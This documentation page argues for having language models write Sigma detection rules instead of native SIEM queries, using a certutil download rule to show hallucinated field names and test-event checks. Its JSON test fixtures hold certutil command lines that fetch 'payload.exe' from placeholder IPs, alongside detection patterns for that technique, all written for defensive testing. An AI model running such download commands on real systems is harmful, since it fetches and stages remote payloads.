---
icon: ai
title: Sigma in the age of AI
description: Why models should write Sigma rather than raw SIEM queries.
badges: ["llm", "review", "pipelines"]
---

Ask a current language model for a Splunk search that finds certutil downloading a file, and it writes one in seconds. Ask for the same thing in KQL for Defender or in [ES|QL](/docs/elastic) for Elastic, and it does that too. Microsoft and Splunk both ship assistants that turn plain English into their own query languages. So a fair question follows. If a model can write the native query directly, why keep Sigma as a step in between?

This page argues that the step matters more now, not less. A model is fast at writing detection logic. It is not reliable at knowing which fields your data has, and it cannot vouch for its own output. Everything that makes a detection trustworthy happens after the text is written: review, testing, versioning and porting. Sigma is the format that makes those steps cheap. The page also covers the cases where a native query is the better output, because there are several.

## The case for skipping Sigma

The argument against an intermediate format is simple and partly right. Every layer between the analyst and the SIEM is something to learn, install and debug. Sigma adds a converter, a set of pipelines and a backend for each target, and each of those has quirks. If a model already writes good [SPL](/docs/splunk), the layer looks like overhead.

The vendors are building for exactly this. Microsoft's [Security Copilot in advanced hunting](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-security-copilot-query-assistant) writes KQL from a question, explains it, and lets you add it to the editor or run it. The [Splunk AI Assistant for SPL](https://help.splunk.com/en/splunk-enterprise/search/splunk-ai-assistant/1.5.0/use-splunk-ai-assistant-for-spl/use-splunk-ai-assistant-for-spl) translates between natural language and SPL in both directions. Both assistants know their own schema, which a general model does not.

Notice what the vendors themselves say about the output. Microsoft's documentation asks you to review the generated query and its results before acting on them. That is the right advice, and it is the core of this page. The question is not whether a model can write a query. It is what you review, how you test it, and what you keep.

## A plausible field name

Language models produce text that looks right. In detection rules, the most common way to look right and be wrong is a field name. A model that has read Sysmon logs, Defender tables, ECS documents and Splunk CIM all at once will mix them, or invent a name that sounds like it belongs to any of them.

The rule below is the kind of draft a model writes when asked for a certutil download detection. It is well formed, it has ATT&CK tags and a sensible level, and it reads well in review. The test events are real certutil command lines. The first target is [Defender XDR](/docs/defender), and the editor also converts the rule for Splunk and ES|QL.

```sigma live targets="kusto@microsoft_xdr,splunk,esql" focus="14-17"
title: Certutil downloads a file
id: 5c2d7a10-4b8e-4f3a-9d61-0e7b2c9a4f18
status: experimental
description: Detects certutil.exe fetching a file from a URL with the URL cache switch.
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLineArguments|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
falsepositives:
  - Administrative scripts that fetch files with certutil
level: high
```
```json events
[
  {"_expect": true, "_note": "download", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "mixed case", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "cert dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

The Defender XDR conversion fails. The `microsoft_xdr` pipeline checks every field against the `DeviceProcessEvents` table and the Sigma names it can map, and the error lists every name it would accept. `CommandLineArguments` is not among them. Switch the target to Splunk or ES|QL and the rule converts without a word of complaint. That query would deploy, run on schedule and never return a result, because no event has that field. The test events show the same thing from the other side: neither download matches.

Before reading on, try to fix the rule in the editor. The Sigma name for the command line of a new process is short, and the test events already use it.

## Catching it before deployment

The fix is `CommandLine`, the name the Sigma [taxonomy](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-taxonomy.md) uses for process creation. With it, the Defender query comes back, both downloads match and the certificate dump does not.

```sigma live targets="kusto@microsoft_xdr,splunk,esql" focus="14-17"
title: Certutil downloads a file
id: 5c2d7a10-4b8e-4f3a-9d61-0e7b2c9a4f18
status: experimental
description: Detects certutil.exe fetching a file from a URL with the URL cache switch.
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
falsepositives:
  - Administrative scripts that fetch files with certutil
level: high
```
```json events
[
  {"_expect": true, "_note": "download", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "mixed case", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "cert dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

Two separate checks caught the mistake, and they catch different things. That difference matters when a model writes most of your rules.

The strict pipeline catches names that exist nowhere. It does not catch a name borrowed from the wrong schema. A model that has seen a lot of Defender KQL may write `ProcessCommandLine` in a Sigma rule. The `microsoft_xdr` pipeline accepts that, because it is a real column in `DeviceProcessEvents`, and the conversion looks fine. This output comes from `sigma convert -t kusto -p microsoft_xdr` with pySigma-backend-kusto 1.0.1, the version this site uses.

```kusto [converted with sigma-cli]
DeviceProcessEvents
| where FolderPath endswith "\\certutil.exe" and (ProcessCommandLine contains "urlcache" and ProcessCommandLine contains "http")
```

The same rule converts for Splunk to a search on a `ProcessCommandLine` field that Sysmon data does not have. Only the test events, written in the Sigma schema, fail on every target. This is why a pipeline that [fails on unmapped fields](/docs/pipelines) and a set of graded test events belong together. The pipeline guards one SIEM. The events guard the rule's meaning everywhere.

> [!WARNING] A clean conversion is not a working rule
> Most backends turn any field name into a query, because they cannot know your data. A hallucinated field produces a valid search that returns nothing, and a silent rule looks the same as a quiet network. Treat "it converted" as a syntax check only.

The metadata needs the same scrutiny. A model can also cite an ATT&CK sub-technique that does not exist, such as `attack.t1218.099`. The `sigma check` command runs pySigma's [ATT&CK tag validator](https://github.com/SigmaHQ/pySigma/blob/main/sigma/validators/core/tags.py), which loads the current ATT&CK data and reports such a tag as `Invalid MITRE ATT&CK tagging`. A native query has no tags to check, so that mistake would sit in a wiki page or an alert description instead.

## Why models write Sigma well

A model writes best in a format that is small, regular and well represented in public text. Sigma fits all three. The detection section has a handful of constructs: selections, field names, modifiers and a condition. The [specification](https://github.com/SigmaHQ/sigma-specification) is short and public, and the [SigmaHQ repository](https://github.com/SigmaHQ/sigma) holds more than 3,000 rules written to one set of conventions.

Those rules are also good examples to put in front of a model. Retrieval works well here: find the closest existing rules, show them to the model, and ask for a new one in the same style. AttackIQ's [SigmAIQ](https://github.com/AttackIQ/SigmAIQ/blob/master/sigmaiq/llm/README.md) does this. It embeds the latest SigmaHQ rules in a vector store and gives an agent tools to search them and convert rules with pySigma. The project labels this part experimental, and it is a useful pattern to copy rather than a product to depend on.

> [!FIELD] SigmaHQ, 2025
> SigmaHQ now pairs rules with [regression test data](https://github.com/SigmaHQ/sigma/tree/master/regression_data). Each rule with status `test` or `stable` must point to a real event sample, and CI fails if the rule does not produce the expected number of matches. The [certutil download rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml) is one example. A model grounded in these rules sees detection logic and the evidence for it side by side.

Researchers who study rule generation keep choosing Sigma as the output. [LLMCloudHunter](https://arxiv.org/abs/2407.05194), from researchers at Ben-Gurion University, used GPT-4o to write Sigma rule candidates from cloud threat reports. The authors report that 99.18% of the candidates converted to Splunk queries. Conversion gives a cheap, offline check that a rule is well formed, with no access to the SIEM needed.

The same research also shows where models fall short. The [SIGMERGE paper](https://www.usenix.org/conference/usenixsecurity26/presentation/cai) at USENIX Security 2026 starts from the observation that general models often write inaccurate Sigma rules. Its fix is to ground the model with security knowledge and known good rules. MITRE's Center for Threat-Informed Defense presented [SigmaGen](https://ctid.mitre.org/events/apac-2025/07%20-%20SigmaGen.pdf) in 2025 with a similar motivation: generic models get ATT&CK mappings and rule syntax wrong.

> [!FIELD] Microsoft, 2026
> Microsoft's [CTI-REALM benchmark](https://www.microsoft.com/en-us/security/blog/2026/03/20/cti-realm-a-new-benchmark-for-end-to-end-detection-rule-generation-with-ai-agents/) asks agents to read a threat report, explore telemetry and produce Sigma rules and KQL, scored against emulated attacks. Removing the CTI-specific tools made every model worse. The lesson for detection teams is that the model is one part of the system. The tools that ground it in real schemas and real data carry much of the result.

## Deterministic conversion

A model asked to translate a rule from SPL to KQL will produce a different answer on a different day. It may drop a condition, change an `endswith` into a `contains`, or pick a different table. Each translation needs its own review, and a fleet of rules translated by hand drifts apart.

A pySigma backend does not drift. The same rule, pipeline and backend version give the same query every time. That makes the backend something you can test once and trust, and it moves the review to the place where a human can do it well. The reviewer reads a short YAML diff, not three generated queries in three languages.

That review gets harder, not easier, as a deployment matures. Once pipelines rename fields, filters add exclusions and correlations wrap rules in aggregation logic, the converted query is long and hard to read. The [Why Sigma](/docs/why) page shows this growth step by step. The Sigma rule stays short because those layers live in separate files. When a model writes or edits a detection, that short rule is the artefact a person can still check.

> [!TIP] Ask the model for the rule and its test events
> Ask for a Sigma rule plus a small JSON set of events it must match and events it must ignore, each graded with `_expect`. A model is good at writing plausible log lines. A wrong field shows up at once, because the events and the rule disagree.

## Intent for agents

AI is also arriving on the other side of the alert. Triage agents and SOC copilots read an alert, gather context and suggest a verdict. A raw query gives such an agent little to work with. It does not say what the author meant to catch, which [log source](/docs/sources) it expects, how severe a match is, or what usually causes false positives.

A Sigma rule carries all of that in fields a program can read: `logsource`, `tags` with ATT&CK IDs, `level`, `falsepositives`, `references` and `description`. An agent that knows a rule is tagged `attack.t1105`, expects process creation events and lists admin scripts as a known false positive can ask better questions about the alert. That metadata survives conversion, because it lives in the source file rather than in the query.

Community platforms are moving the same way. [detections.ai](https://detections.ai) is a community platform where detection engineers share and rate rules. Its investors at [S Ventures](https://www.sentinelone.com/s-ventures/blog/s-ventures-investment-in-detections-ai/) describe it as AI-native, able to turn new threat intelligence into detection logic and to translate rules between SIEMs. A [tool directory](https://cybersectools.com/tools/detectionsai-detections) lists Sigma, KQL and SPL among its formats. The workflow its team [describes](https://medium.com/@harrisonpomeroy/intel-to-detection-outcomes-5bd0b4485ed1) still ends with an engineer reviewing the suggested logic. Box's security team makes the same point about its own [intel-to-detection work](https://blog.box.com/big-cybersecurity-bets-part-2). It warns that AI-drafted detections can be sound on paper and brittle in production, so its analysts move from writing to reviewing. A shared, readable rule format is what makes that review and that sharing practical across teams with different SIEMs.

## Where native queries win

Sigma is the wrong output for a lot of good work. Interactive hunting is the clearest case. When an analyst asks Copilot or the Splunk assistant a question at 2 a.m., the answer is a query to run once and throw away. Writing Sigma first would only slow them down. Keep Sigma for the detections you keep.

Sigma also cannot express everything a SIEM can. It matches fields in single events, and its [correlation rules](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md) add counts, distinct values, sums, averages, percentiles and time ordering. It has no joins across tables, no lookups against asset or identity data, and no baselines or anomaly models. A detection that depends on those belongs in the native language, and a model is a fine way to draft it. Store it in version control with test data all the same.

Finally, a team that runs one SIEM and plans to stay on it gains less from portability. The review and testing arguments still apply, but they can be met with native queries and good tests. The case for Sigma is strongest when you run more than one platform, share rules with others, or expect to migrate.

## A workflow that holds up

None of this means keeping models away from detection work. It means putting their output where it can be checked. The workflow below uses a model for what it does well and the Sigma toolchain for what a model cannot do.

<Steps>

### Draft in Sigma

Give the model the threat report, the two or three closest SigmaHQ rules, and the field list of your target log source. Ask for a Sigma rule with tags, `falsepositives` and `level`, plus graded test events.

### Validate and convert

Run `sigma check` to catch invalid tags and structure problems. Convert with a pipeline that fails on unknown fields, so an invented name stops the build. The [CI checks](/docs/pipelines#ci-checks) section shows how.

### Test against events

Run the rule against its own events and against a sample of real data from your SIEM. A rule that matches its test events but nothing in production usually has a field your data does not carry.

### Review the rule

Review the Sigma diff in a pull request, as you would any code. The converted query is a build artefact, so read it when something looks wrong rather than for every change.

</Steps>

## References

- [Sigma specification](https://github.com/SigmaHQ/sigma-specification)
- [Sigma taxonomy appendix](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-taxonomy.md)
- [Sigma correlation rules specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md)
- [SigmaHQ rule repository](https://github.com/SigmaHQ/sigma)
- [SigmaHQ regression test data](https://github.com/SigmaHQ/sigma/tree/master/regression_data)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [pySigma ATT&CK tag validator](https://github.com/SigmaHQ/pySigma/blob/main/sigma/validators/core/tags.py)
- [pySigma Kusto backend field validation](https://github.com/AttackIQ/pySigma-backend-kusto/blob/main/sigma/pipelines/kusto_common/errors.py)
- [AttackIQ SigmAIQ LLM tools](https://github.com/AttackIQ/SigmAIQ/blob/master/sigmaiq/llm/README.md)
- [Microsoft: Security Copilot query assistant in advanced hunting](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-security-copilot-query-assistant)
- [Splunk: Use Splunk AI Assistant for SPL](https://help.splunk.com/en/splunk-enterprise/search/splunk-ai-assistant/1.5.0/use-splunk-ai-assistant-for-spl/use-splunk-ai-assistant-for-spl)
- [LLMCloudHunter (arXiv 2407.05194)](https://arxiv.org/abs/2407.05194)
- [Cai et al., From Texts to Rules (USENIX Security 2026)](https://www.usenix.org/conference/usenixsecurity26/presentation/cai)
- [MITRE CTID: SigmaGen (APAC workshop, 2025)](https://ctid.mitre.org/events/apac-2025/07%20-%20SigmaGen.pdf)
- [Microsoft: CTI-REALM benchmark](https://www.microsoft.com/en-us/security/blog/2026/03/20/cti-realm-a-new-benchmark-for-end-to-end-detection-rule-generation-with-ai-agents/)
- [CTI-REALM paper (arXiv 2603.13517)](https://arxiv.org/abs/2603.13517)
- [detections.ai](https://detections.ai)
- [S Ventures: investment in detections.ai](https://www.sentinelone.com/s-ventures/blog/s-ventures-investment-in-detections-ai/)
- [Intel to detection outcomes](https://medium.com/@harrisonpomeroy/intel-to-detection-outcomes-5bd0b4485ed1)
- [Box: Closing the intelligence-to-detection gap](https://blog.box.com/big-cybersecurity-bets-part-2)
